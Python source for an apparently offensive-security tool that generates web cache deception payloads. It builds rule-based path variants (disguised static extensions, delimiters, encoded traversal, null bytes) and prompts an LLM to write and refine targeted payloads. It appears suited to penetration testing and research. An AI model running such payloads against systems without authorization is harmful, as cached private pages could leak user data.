"""
CacheDeceptionHunter - Payload Generator
基于规则模板和 LLM 语义分析的智能 Payload 生成器
"""

import random
import string
from typing import List, Optional
from dataclasses import dataclass
from openai import OpenAI

@dataclass
class Payload:
    """单个 Payload 的数据结构"""
    path: str
    method: str = "GET"
    description: str = ""
    category: str = ""

class RuleBasedGenerator:
    """基于规则模板的 Payload 生成器，覆盖经典变形"""

    STATIC_EXTENSIONS = [
        '.js', '.css', '.png', '.jpg', '.jpeg', '.ico', '.svg', 
        '.gif', '.woff', '.woff2', '.ttf', '.eot', '.map', '.json'
    ]
    
    SEPARATORS = [';', '%3B', '&', '%26']
    
    PATH_TRAVERSAL = ['..', '%2e%2e', '.%2e', '%2e.']
    
    def __init__(self, max_variants: int = 30):
        self.max_variants = max_variants
    
    def generate(self, base_path: str) -> List[Payload]:
        """根据一个基础路径生成所有规则变体"""
        base_path = base_path.rstrip('/')
        payloads = []
        
        # 1. 添加随机路径段
        for _ in range(5):
            rand_seg = self._random_string()
            payloads.append(Payload(
                path=f"{base_path}/{rand_seg}",
                description="随机路径段",
                category="path_append"
            ))
        
        # 2. 静态扩展伪装
        for ext in self.STATIC_EXTENSIONS[:8]:
            rand_seg = self._random_string()
            payloads.append(Payload(
                path=f"{base_path}/{rand_seg}{ext}",
                description=f"伪装为{ext}文件",
                category="static_disguise"
            ))
        
        # 3. 分隔符差异
        for sep in self.SEPARATORS:
            rand_seg = self._random_string()
            payloads.append(Payload(
                path=f"{base_path}{sep}{rand_seg}.js",
                description=f"使用分隔符 {sep}",
                category="delimiter"
            ))
        
        # 4. 路径遍历
        for trav in self.PATH_TRAVERSAL:
            rand_seg = self._random_string()
            payloads.append(Payload(
                path=f"{base_path}/{trav}/{rand_seg}.js",
                description=f"路径遍历 {trav}",
                category="path_traversal"
            ))
        
        # 5. 编码变体
        payloads.append(Payload(
            path=f"{base_path}/%2e%2e/{self._random_string()}.js",
            description="URL编码路径遍历",
            category="encoding"
        ))
        payloads.append(Payload(
            path=f"{base_path}/{self._random_string()}%2ejs",
            description="URL编码扩展名",
            category="encoding"
        ))
        
        # 6. 大小写变体
        for case_ext in ['.JS', '.Js', '.jS']:
            rand_seg = self._random_string()
            payloads.append(Payload(
                path=f"{base_path}/{rand_seg}{case_ext}",
                description=f"大小写变体 {case_ext}",
                category="case_variant"
            ))
        
        # 7. 空字节注入
        rand_seg = self._random_string()
        payloads.append(Payload(
            path=f"{base_path}/{rand_seg}.js%00.html",
            description="空字节截断",
            category="null_byte"
        ))
        
        # 8. 双扩展名
        rand_seg = self._random_string()
        payloads.append(Payload(
            path=f"{base_path}/{rand_seg}.js.css",
            description="双扩展名",
            category="double_ext"
        ))
        
        return payloads[:self.max_variants]
    
    def _random_string(self, length: int = 3) -> str:
        return ''.join(random.choices(string.ascii_lowercase, k=length))


class AIEnhancedGenerator:
    """利用 LLM 语义理解，生成更精准的 Payload"""

    SYSTEM_PROMPT = """你是一个世界顶级的 Web 安全专家，专门研究 Web 缓存欺骗漏洞。
你的任务是根据用户提供的目标端点 URL 和该端点的响应内容摘要，生成可能触发缓存欺骗的高质量测试 Payload。

生成 Payload 时请遵循以下原则：
1. 分析 URL 路径中的关键词（如 profile, api, user, admin）推断业务功能
2. 结合响应内容类型（JSON, HTML, XML）推测潜在的文件扩展名伪装方式
3. 使用分隔符（; 和 %3B）尝试在 Java Spring 等框架中制造矩阵变量
4. 尝试路径遍历和静态扩展名的组合
5. 考虑 CDN 缓存规则，如结尾为 .js/.css 的路径可能被自动缓存
6. 每个 Payload 都要有独特的测试目的，避免重复

返回格式：每行一个 Payload，仅包含路径（不要含域名），无需任何解释。"""

    def __init__(self, llm_client: OpenAI, model: str = "deepseek-chat"):
        self.llm = llm_client
        self.model = model
    
    def generate(
        self, 
        base_url: str, 
        base_path: str, 
        response_body_preview: str = "",
        count: int = 20
    ) -> List[Payload]:
        """根据端点上下文，让 LLM 生成针对性 Payload"""
        
        user_message = f"""目标端点完整 URL: {base_url}{base_path}
响应内容预览（前500字符）:
{response_body_preview[:500]}

请生成 {count} 个测试 Payload。"""

        try:
            response = self.llm.chat.completions.create(
                model=self.model,
                messages=[
                    {"role": "system", "content": self.SYSTEM_PROMPT},
                    {"role": "user", "content": user_message}
                ],
                temperature=0.8,
                max_tokens=500
            )
            
            paths = response.choices[0].message.content.strip().split('\n')
            payloads = []
            for path in paths:
                path = path.strip()
                if path and not path.startswith('#'):
                    payloads.append(Payload(
                        path=path,
                        description="AI 生成",
                        category="ai_enhanced"
                    ))
            return payloads
            
        except Exception as e:
            print(f"❌ AI Payload 生成失败: {e}")
            return []


class AdaptivePayloadGenerator:
    """
    自适应 Payload 生成器
    结合规则模板和 AI 增强，根据反馈动态调整策略
    """

    def __init__(
        self,
        llm_client: Optional[OpenAI] = None,
        use_ai: bool = True
    ):
        self.rule_gen = RuleBasedGenerator()
        self.ai_gen = AIEnhancedGenerator(llm_client) if use_ai and llm_client else None
        self.failed_patterns = set()
        self.successful_patterns = set()
    
    def generate_initial_payloads(
        self,
        base_path: str,
        base_url: str = "",
        response_body_preview: str = ""
    ) -> List[Payload]:
        """生成初始 Payload 集"""
        rule_payloads = self.rule_gen.generate(base_path)
        
        ai_payloads = []
        if self.ai_gen:
            ai_payloads = self.ai_gen.generate(
                base_url, 
                base_path, 
                response_body_preview,
                count=20
            )
        
        all_payloads = self._deduplicate(rule_payloads + ai_payloads)
        return all_payloads
    
    def refine_payloads(
        self,
        base_path: str,
        feedback: str
    ) -> List[Payload]:
        """根据反馈精炼 Payload"""
        if not self.ai_gen:
            return []
        
        refine_prompt = f"""之前的 Payload 测试结果反馈:
{feedback}

原始端点路径: {base_path}

请根据反馈生成 10 个新的 Payload 变体，避开已经证明无效的模式。"""
        
        try:
            response = self.ai_gen.llm.chat.completions.create(
                model=self.ai_gen.model,
                messages=[
                    {"role": "system", "content": self.ai_gen.SYSTEM_PROMPT},
                    {"role": "user", "content": refine_prompt}
                ],
                temperature=0.9,
                max_tokens=300
            )
            
            paths = response.choices[0].message.content.strip().split('\n')
            return [
                Payload(path=p.strip(), description="精炼 Payload", category="refined")
                for p in paths if p.strip() and not p.strip().startswith('#')
            ]
        except Exception as e:
            print(f"❌ Payload 精炼失败: {e}")
            return []
    
    def _deduplicate(self, payloads: List[Payload]) -> List[Payload]:
        seen = set()
        unique = []
        for p in payloads:
            if p.path not in seen:
                seen.add(p.path)
                unique.append(p)
        return unique